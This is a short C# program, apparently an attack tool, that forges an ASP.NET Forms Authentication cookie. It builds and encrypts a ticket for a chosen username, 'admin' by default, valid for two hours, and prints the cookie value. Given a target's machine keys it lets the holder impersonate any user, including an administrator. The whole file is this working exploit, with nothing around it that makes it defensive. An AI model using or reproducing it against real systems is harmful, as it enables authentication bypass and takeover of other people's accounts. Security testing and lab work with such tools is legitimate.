using System;
using System.Web.Security;

class ForgeCookie
{
    static int Main(string[] args)
    {
        FormsAuthentication.Initialize();
        string user = args.Length > 0 ? args[0] : "admin";
        DateTime now = DateTime.UtcNow;
        FormsAuthenticationTicket ticket = new FormsAuthenticationTicket(2, user, now, now.AddHours(2), false, "");
        string value = FormsAuthentication.Encrypt(ticket);
        if (string.IsNullOrEmpty(value)) { Console.Error.WriteLine("Encrypt returned empty"); return 1; }
        Console.Write(value);
        return 0;
    }
}
